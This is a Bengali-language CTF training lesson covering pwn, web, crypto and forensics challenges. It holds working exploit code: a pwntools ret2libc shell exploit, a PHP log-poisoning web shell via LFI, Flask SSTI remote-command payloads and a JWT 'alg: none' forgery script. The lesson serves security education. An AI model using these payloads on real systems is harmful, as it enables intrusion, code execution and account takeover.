# ক্লাস ২৯: CTF Mastery ও Competitive Hacking 🏁

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Web, Crypto, Pwn, RE basics

---

## 🎯 এই ক্লাসে যা শিখবেন

- CTF category breakdown ও strategies
- Web CTF technique (LFI, SSTI, SSRF chains)
- Pwn CTF (pwntools mastery)
- Crypto CTF (xor, RSA, custom cipher)
- Reversing CTF (decompilation tricks)
- CTF to Career path

---

## ১. CTF Categories Overview

```
CTF Categories:

Web:
├── SQL Injection (blind, stacked)
├── XSS (CSP bypass, DOM)
├── SSRF / XXE / SSTI
├── Deserialization
└── JWT / OAuth attacks

Pwn (Binary Exploitation):
├── Buffer Overflow (ret2libc, ROP)
├── Format String
├── Heap (UAF, double free)
└── Kernel pwn

Reversing:
├── ELF/PE unpacking
├── Dynamic analysis (patch instructions)
├── Anti-debug bypass
└── VM/custom bytecode RE

Crypto:
├── XOR (known plaintext)
├── RSA (small e, common modulus)
├── AES (ECB, Padding Oracle)
└── Custom cipher analysis

Forensics:
├── Steganography (PNG, WAV, PDF)
├── Memory dump analysis (volatility)
├── PCAP analysis
└── File carving

Misc:
├── OSINT
├── Pyjail escape
└── Web scraping challenges
```

---

## ২. Pwntools — Exploit Framework

```python
#!/usr/bin/env python3
# ctf_pwn_template.py — standard CTF pwn template

from pwn import *

# ─── Connection Setup ─────────────────────────────────────
elf = ELF("./challenge", checksec=True)
libc = ELF("./libc.so.6") if os.path.exists("./libc.so.6") else None

context.binary = elf
context.log_level = "info"  # debug for verbose

# Local vs Remote:
if args.REMOTE:
    io = remote("pwn.example.com", 1337)
elif args.GDB:
    io = gdb.debug("./challenge", gdbscript="""
        b *vulnerable_function
        c
    """)
else:
    io = process("./challenge")

# ─── Helper Functions ─────────────────────────────────────
def send_payload(payload):
    io.sendlineafter(b"Enter input: ", payload)

def leak_address():
    """Format string leak example"""
    io.sendlineafter(b"name: ", b"%p.%p.%p.%p.%p.%p.%p.%p")
    io.recvuntil(b"Hello, ")
    leaks = io.recvline().strip().split(b".")
    return [int(x, 16) for x in leaks]

# ─── Buffer Overflow ──────────────────────────────────────
offset = 72  # cyclic দিয়ে খুঁজুন

# ret2libc:
puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main_addr = elf.symbols["main"]
pop_rdi = 0x0000000000401234  # ROPgadget --binary challenge | grep "pop rdi"

# Stage 1: libc leak
payload = flat(
    b"A" * offset,
    pop_rdi,
    puts_got,
    puts_plt,
    main_addr
)
send_payload(payload)
puts_addr = u64(io.recvline().strip().ljust(8, b"\x00"))
log.success(f"puts @ {hex(puts_addr)}")

# libc base:
libc_base = puts_addr - libc.sym["puts"]
system = libc_base + libc.sym["system"]
bin_sh = libc_base + next(libc.search(b"/bin/sh"))
ret_gadget = libc_base + 0x23a5e  # for stack alignment

log.success(f"libc base: {hex(libc_base)}")
log.success(f"system: {hex(system)}")

# Stage 2: shell
payload = flat(
    b"A" * offset,
    ret_gadget,   # stack alignment
    pop_rdi,
    bin_sh,
    system
)
io.sendlineafter(b"Enter:", payload)
io.interactive()
```

---

## ৩. Web CTF Tricks

```python
#!/usr/bin/env python3
# ctf_web_tricks.py

import requests, re, hashlib, itertools
from urllib.parse import quote

session = requests.Session()
BASE = "http://ctf.challenge.com"

# ─── LFI → RCE (PHP log poisoning) ───────────────────────
# Step 1: Access logs এ PHP code inject করুন:
session.get(BASE, headers={"User-Agent": "<?php system($_GET['cmd']); ?>"})

# Step 2: LFI দিয়ে log পড়ুন + cmd execute করুন:
r = session.get(f"{BASE}/?page=../../../var/log/apache2/access.log&cmd=id")
print(r.text)  # uid=www-data!

# ─── PHP Type Juggling ─────────────────────────────────────
# if ($pass == "0" + hash) → 0e... == 0e... → TRUE!
# Known md5 magic hashes (produce "0e..."):
MD5_MAGIC = ["QNKCDZO", "0e830400451993494058024219903391",
             "240610708", "s878926199a"]
for m in MD5_MAGIC:
    h = hashlib.md5(m.encode()).hexdigest()
    if h.startswith("0e") and h[2:].isdigit():
        print(f"Magic: {m} → {h}")

# ─── Flask SSTI ────────────────────────────────────────────
# Template injection → RCE:
SSTI_PAYLOADS = [
    # Python class RCE:
    "{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip()}}",
    # Simplified (if subclasses available at index 396 - adjust!):
    "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
]

def test_ssti(url, param):
    for p in SSTI_PAYLOADS:
        r = session.post(url, data={param: p})
        if "uid=" in r.text:
            print(f"[+] RCE! Payload: {p[:50]}...")
            print(r.text[:200])
            break

# ─── JWT None Algorithm ────────────────────────────────────
import jwt, base64, json

def forge_jwt_none(original_token, new_payload):
    """alg: none attack"""
    header = {"alg": "none", "typ": "JWT"}
    h = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b"=")
    p = base64.urlsafe_b64encode(json.dumps(new_payload).encode()).rstrip(b"=")
    return f"{h.decode()}.{p.decode()}."  # empty signature!

original = session.cookies.get("token")
forged = forge_jwt_none(original, {"user": "admin", "role": "admin"})
session.cookies.set("token", forged)
r = session.get(f"{BASE}/admin")
print(r.text)
```

---

## ৪. Crypto CTF

```python
#!/usr/bin/env python3
# ctf_crypto.py

from Crypto.Util.number import *
from sympy import isprime
import gmpy2

# ─── XOR Known Plaintext ─────────────────────────────────
def xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

# FLAG!!! prefix জানা থাকলে:
ciphertext = bytes.fromhex("38271a4d3b4c4d1a4d3b4c1a4d4c4d")
known_plain = b"FLAG{"
key_part = xor_bytes(ciphertext[:5], known_plain)
print(f"Key part: {key_part}")

# ─── RSA Small e (Broadcast) ─────────────────────────────
# Hastad's Broadcast: same message, e=3, 3 different n
from functools import reduce
import gmpy2

def crt(remainders, moduli):
    M = reduce(lambda x, y: x*y, moduli)
    result = 0
    for r, m in zip(remainders, moduli):
        Mi = M // m
        _, inv, _ = gmpy2.gcdext(Mi, m)
        result += r * Mi * int(inv)
    return result % M

n1, n2, n3 = ..., ..., ...  # 3 moduli
c1, c2, c3 = ..., ..., ...  # 3 ciphertexts (same msg, e=3)

m_cubed = crt([c1, c2, c3], [n1, n2, n3])
m, exact = gmpy2.iroot(m_cubed, 3)
print(long_to_bytes(m))

# ─── Custom Cipher Analysis ───────────────────────────────
# Frequency analysis:
from collections import Counter

def freq_analysis(ciphertext):
    """Monoalphabetic substitution analysis"""
    freq = Counter(c for c in ciphertext if c.isalpha())
    total = sum(freq.values())
    sorted_freq = sorted(freq.items(), key=lambda x: -x[1])

    # English frequency: E,T,A,O,I,N,S,H,R,D,L,U
    english_freq = "ETAOINSHRDLU"

    mapping = {}
    for i, (cipher_char, _) in enumerate(sorted_freq[:12]):
        mapping[cipher_char.lower()] = english_freq[i].lower()
        mapping[cipher_char.upper()] = english_freq[i].upper()

    decoded = "".join(mapping.get(c, c) for c in ciphertext)
    return decoded, mapping
```

---

## ৫. Forensics CTF

```bash
# ─── Steganography ───────────────────────────────────────
# PNG:
zsteg image.png           # LSB steg
steghide extract -sf image.jpg -p ""  # no password
stegsolve image.png      # Java tool, visual planes

# WAV audio:
sonic-visualiser audio.wav  # spectrogram view!
# DeepSound, Audacity

# PDF:
pdfid malicious.pdf       # suspicious objects
pdf-parser --object N malicious.pdf

# ─── Memory Analysis (Volatility 3) ─────────────────────
vol3 -f memory.dmp windows.info  # OS detect
vol3 -f memory.dmp windows.pslist     # processes
vol3 -f memory.dmp windows.netscan    # network
vol3 -f memory.dmp windows.dumpfiles  # extract files
vol3 -f memory.dmp windows.malfind    # injected code!

# Find hidden process:
vol3 -f memory.dmp windows.pstree | grep -v System

# ─── PCAP Analysis ────────────────────────────────────────
wireshark capture.pcap &

# Follow TCP streams:
# Filter: tcp.stream eq 0

# Extract files:
tshark -r capture.pcap --export-objects http,./extracted

# Extract credentials:
# Filter: ftp|smtp|http
tshark -r capture.pcap -Y "ftp" -T fields -e ftp.request.command -e ftp.request.arg

# ─── File Carving ─────────────────────────────────────────
foremost -t all -i disk.img -o carved/
binwalk -e firmware.bin   # embedded files
```

---

## ৬. CTF Resources ও Platforms

```
CTF Platforms:
├── PicoCTF (picoctf.org) — beginner friendly
├── CTFtime (ctftime.org) — all upcoming CTFs
├── HackTheBox CTF (hackthebox.eu/ctf)
├── CTFd (self-hosted CTF platform)
└── pwn.college — modern exploit education

Practice:
├── pwnable.kr — binary exploitation
├── cryptohack.org — cryptography
├── websec.fr — web challenges
├── reversing.kr — reversing
└── exploit.education — stack/heap

Writeups (learn from others):
├── CTFtime.org → Events → Write-ups
├── github.com/ctfs/write-ups
└── medium.com tag: CTF

Tools Must-Have:
├── GDB + pwndbg/peda/GEF
├── pwntools (python)
├── Ghidra / IDA Free
├── CyberChef (swiss army knife)
├── ROPgadget, ropper
└── volatility3, foremost, binwalk

CTF Team Tips:
├── Team formation (HTB/Discord)
├── Knowledge sharing
├── Specialize + generalize
└── Speed matters! (race against others)

CTF → Career:
├── Top 50 CTFtime → job offers!
├── DEF CON CTF finals → legendary
├── Google CTF → direct hiring
└── PlaidCTF, HITCON, TokyoWesterns
```

---

## ✅ চেকলিস্ট

- [ ] PicoCTF সব beginner challenges করেছি
- [ ] pwntools দিয়ে ret2libc exploit লিখেছি
- [ ] SSTI challenge করেছি
- [ ] Padding oracle crypto challenge করেছি
- [ ] Memory dump analyze করেছি (volatility)
- [ ] CTFtime তে upcoming CTF register করেছি
- [ ] HackTheBox retirement machine solve করেছি
- [ ] CTF writeup blog পোস্ট লিখেছি

---

[⬅️ Class 28: Bug Bounty](class-28.md) | [🏠 হোম](README.md) | [➡️ Class 30: Career Roadmap](class-30.md)
